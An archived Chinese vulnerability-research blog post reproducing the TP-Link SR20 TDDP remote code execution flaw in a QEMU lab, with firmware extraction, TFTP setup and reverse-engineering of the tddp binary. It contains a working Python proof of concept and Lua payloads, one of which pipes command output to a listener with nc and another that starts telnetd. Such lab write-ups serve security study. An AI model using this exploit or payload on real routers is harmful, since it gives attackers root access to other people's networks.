---
title: TP-Link SR20 本地网络远程代码执行漏洞复现
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/TP-Link-SR20-%E6%9C%AC%E5%9C%B0%E7%BD%91%E7%BB%9C%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.html
published_at: '2025-03-28'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- Hexo Theme Redefine
- IOT
- CVE
- TP-Link
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:39862be9d5c20bd5f435cc2622ce2ac1d1ecab2adb47b7b2ecf4e861800b200b
---

> **原文标题**：TP-Link SR20 本地网络远程代码执行漏洞复现
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/TP-Link-SR20-%E6%9C%AC%E5%9C%B0%E7%BD%91%E7%BB%9C%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.html>
> **发布日期**：2025-03-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 固件下载

[下载地址](https://www.tp-link.com/us/support/download/sr20/#Firmware)

# 固件提取

```iseeu
binwalk -Me tpra_sr20v1_us-up-ver1-2-1-P522_20180518-rel77140_2018-05-21_08.42.04.bin
```

![image-20250328212819323](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328212819323.png)

image-20250328212819323

![image-20250328212856403](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328212856403.png)

image-20250328212856403

已知该固件的协议是`tddp`（网上说的，我用`firmwalker`扫描没说`webserver`是哪个）

找一下该文件在`/usr/bin/tddp`；

![image-20250328213457467](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328213457467.png)

image-20250328213457467

并且该文件是小端序`arm-32`的。

# 搭建测试环境

## 本地测试

使用`qemu-arm-static`测试环境，注意加`-L`

![image-20250328214149361](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328214149361.png)

image-20250328214149361

## qemu虚拟机

首先去下载arm系统文件

![image-20250328214352296](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328214352296.png)

image-20250328214352296

```iseeu
wget https://people.debian.org/~aurel32/qemu/armhf/debian_wheezy_armhf_standard.qcow2
wget https://people.debian.org/~aurel32/qemu/armhf/initrd.img-3.2.0-4-vexpress
wget https://people.debian.org/~aurel32/qemu/armhf/vmlinuz-3.2.0-4-vexpress
```

`tplinknet.sh`：

```iseeu
sudo tunctl -t tap0 -u `whoami`  # 为了与 QEMU 虚拟机通信，添加一个虚拟网卡
sudo ifconfig tap0 10.10.10.1/24 # 为添加的虚拟网卡配置 IP 地址
```

![image-20250328215516563](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328215516563.png)

image-20250328215516563

`tplinkrun.sh`：

```iseeu
#!/bin/sh
qemu-system-arm \
	-M vexpress-a9 \
	-kernel /home/lxxxt/qemu-images/arm/vmlinuz-3.2.0-4-vexpress \
	-initrd /home/lxxxt/qemu-images/arm/initrd.img-3.2.0-4-vexpress \
	-drive if=sd,file=/home/lxxxt/qemu-images/arm/debian_wheezy_armhf_standard.qcow2 \
	-append "root=/dev/mmcblk0p2 console=ttyAMA0" \
	-net nic -net tap,ifname=tap0,script=no,downscript=no -nographic
```

这里需要注意的是我提示了`debian_wheezy_armhf_standard.qcow2` 的大小是 25GB，但qemu的要求是2的幂，所以要`resize`

```iseeu
qemu-img resize /home/lxxxt/qemu-images/arm/debian_wheezy_armhf_standard.qcow2 32G
```

![image-20250328233953898](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328233953898.png)

image-20250328233953898

接着就是配置网络

```iseeu
ifconfig eth0 10.10.10.2/24
```

![image-20250328234047003](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328234047003.png)

image-20250328234047003

![image-20250328234108488](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250328234108488.png)

image-20250328234108488

现在可以将文件系统传进来了，有很多种方法，我是用tar打包后python开端口在qemu里面wget

```iseeu
#myubuntu
tar -cvf squashfs-root.tar squashfs-root
python3 -m http.server

#qemu
wget http://10.10.10.1:8000/squashfs-root.tar
tar -xvf squashfs-root.tar squashfs-root

#start server
mount -o bind /dev ./squashfs-root/dev/
mount -t proc /proc/ ./squashfs-root/proc/
chroot . sh
```

## 搭建TFTP Server

```iseeu
sudo apt install atftpd
```

- 编辑 `/etc/default/atftpd` 文件，`USE_INETD=true` 改为 `USE_INETD=false`
- 修改 `/srv/tftp` 为 `/tftpboot`

```iseeu
USE_INETD=false
# OPTIONS below are used only with init script
OPTIONS="--tftpd-timeout 300 --retry-timeout 5 --mcast-port 1758 --mcast-addr 239.239.239.0-255 --mcast-ttl 1 --maxthread 100 --verbose=5 /tftpboot"
```

然后执行

```iseeu
sudo mkdir /tftpboot
sudo chmod 777 /tftpboot
sudo systemctl start atftpd # 启动 atftpd
sudo systemctl status atftpd # 查看atffpd服务状态
```

在 atftp 的根目录 `/tftpboot` 下写入 payload 文件

payload 文件内容为：

```iseeu
function config_test(config)
  os.execute("id | nc 10.10.10.1 1337")
end
```

# 漏洞复现

> TP-Link SR20 设备运行了 V1 版本的 TDDP 协议，V1 版本无需认证，只需往 SR20 设备的 UDP 1040 端口发送数据，且数据的第二字节为 `0x31` 时，SR20 设备会连接发送该请求设备的 TFTP 服务下载相应的文件并使用 LUA 解释器以 root 权限来执行，这就导致存在远程代码执行漏洞

也就是说我们的步骤为：

1. QEMU 虚拟机中启动 tddp 程序
2. 宿主机使用 NC 监听端口
3. 执行 POC，获取命令执行结果

POC：

```iseeu
#!/usr/bin/python3

# Copyright 2019 Google LLC.
# SPDX-License-Identifier: Apache-2.0

# Create a file in your tftp directory with the following contents:
#
#function config_test(config)
#  os.execute("telnetd -l /bin/login.sh")
#end
#
# Execute script as poc.py remoteaddr filename

import sys
import binascii
import socket

port_send = 1040
port_receive = 61000

tddp_ver = "01"
tddp_command = "31"
tddp_req = "01"
tddp_reply = "00"
tddp_padding = "%0.16X" % 00

tddp_packet = "".join([tddp_ver, tddp_command, tddp_req, tddp_reply, tddp_padding])

sock_receive = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock_receive.bind(('', port_receive))

# Send a request
sock_send = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
packet = binascii.unhexlify(tddp_packet)
argument = "%s;arbitrary" % sys.argv[2]
packet = packet + argument.encode()
sock_send.sendto(packet, (sys.argv[1], port_send))
sock_send.close()

response, addr = sock_receive.recvfrom(1024)
r = response.encode('hex')
print(r)
```

成功复现漏洞

![image-20250329000457783](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329000457783.png)

image-20250329000457783

# 漏洞分析

因为有的地方没有符号，我用的是通过搜索字符串去寻找某个地方，并且看到有一个博主的方法是根据库函数大致判断程序会完成哪些功能，再确定切入点，通过回溯的方法进行梳理，最后查到主函数的位置；

这里以recvfrom作为切入点

![image-20250329002251061](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329002251061.png)

image-20250329002251061

![image-20250329002355328](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329002355328.png)

image-20250329002355328

这里发现recvfrom函数的第二个参数是`a1+45083`，也就是说我们传入的数据在a1的偏移45083处，并且下面的两条判断猜测是判断协议版本（这里可能是经验而谈吧，先记住）

然后继续往上回溯

![image-20250329001757873](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329001757873.png)

image-20250329001757873

这里就比较熟悉了，对套接字进行绑定，绑定到1040端口，其实我本身搜字符串也是直接搜到了这里，因为我们运行服务时就是这样；

![image-20250329002700949](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329002700949.png)

image-20250329002700949

我们找到前面之后，就可以分析recvfrom后面的流程了，毕竟漏洞是从接收数据之后触发的；

![image-20250329003402798](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329003402798.png)

image-20250329003402798

![image-20250329003606676](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329003606676.png)

image-20250329003606676

![image-20250329003415641](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329003415641.png)

image-20250329003415641

当我们传入的tddp协议包的第二个字节为0x31时

![image-20250329003832245](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329003832245.png)

image-20250329003832245

![image-20250329003929939](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329003929939.png)

image-20250329003929939

这已经可以看出是个命令拼接了；

tftp是一个传输文件的简单协议 -gr参数后跟要获取/下载的文件名与服务器IP地址：`tftp -gr 文件名 资源服务器ip`

![image-20250329004203099](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329004203099.png)

image-20250329004203099

而这里是限制我们poc中用的payload，里面固定的函数名和参数名；

## POC解释

tddp协议：

![image-20250329004637668](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250329004637668.png)

image-20250329004637668

```iseeu
import sys
import binascii
import socket

port_send = 1040 # 发送数据到 1040 端口。
port_receive = 61000 #  监听 61000 端口，等待设备响应。

tddp_ver = "01" # TDDP 版本号
tddp_command = "31" # TDDP 命令（可能代表某个特定操作）
tddp_req = "01" # 请求标志;TDDP 请求标志（01）：表明该数据包是一个请求。
tddp_reply = "00" # 响应标志;通常在请求数据包中为 00，表示不包含响应。
tddp_padding = "%0.16X" % 00 # 16 字节填充;填充 tddp_padding：保持数据包长度，可能用于对齐数据。

tddp_packet = "".join([tddp_ver, tddp_command, tddp_req, tddp_reply, tddp_padding]) # 最终拼接成 16 进制字符串;

sock_receive = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) # 创建 UDP socket，用于接收数据。
sock_receive.bind(('', port_receive)) # 绑定本机 port_receive（61000 端口），监听来自设备的 UDP 响应。

# Send a request
sock_send = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
packet = binascii.unhexlify(tddp_packet)  # 将十六进制字符串转换为字节流; 将 TDDP 数据包转换为二进制格式，可以直接通过 UDP 发送。
#sys.argv[1] → 目标 IP 地址（用户输入）。
#sys.argv[2] → 追加的 参数（可能是命令）。
#argument.encode() → 转换为字节流，追加到 TDDP 请求数据包。
#sock_send.sendto(packet, (sys.argv[1], port_send)) → 发送 UDP 数据包。
argument = "%s;arbitrary" % sys.argv[2] # 读取用户输入参数
packet = packet + argument.encode() # 追加参数并编码为字节
sock_send.sendto(packet, (sys.argv[1], port_send))  # 发送到目标 IP 和端口
sock_send.close()

response, addr = sock_receive.recvfrom(1024)  # 最多接收 1024 字节数据
r = response.encode('hex')  # 将返回的数据转换为十六进制字符串
print(r)  # 输出响应数据
```

# 参考文章

[重现 TP-Link SR20 本地网络远程代码执行漏洞](https://paper.seebug.org/879/#_1)

[对TP-Link SR20 tddp协议漏洞的详细逆向研究](https://blog.csdn.net/weixin_43815930/article/details/107601747)

[TP Link SR20 ACE漏洞分析](https://xz.aliyun.com/news/5685?time__1311=Yq+xgiDQ0=qiqGXemjCGOfDCCDkFd8DcioD&u_atoken=b8761fb9b3225f403f0bf13ce884bb41&u_asig=0a472f8317431784677522465e00cf)
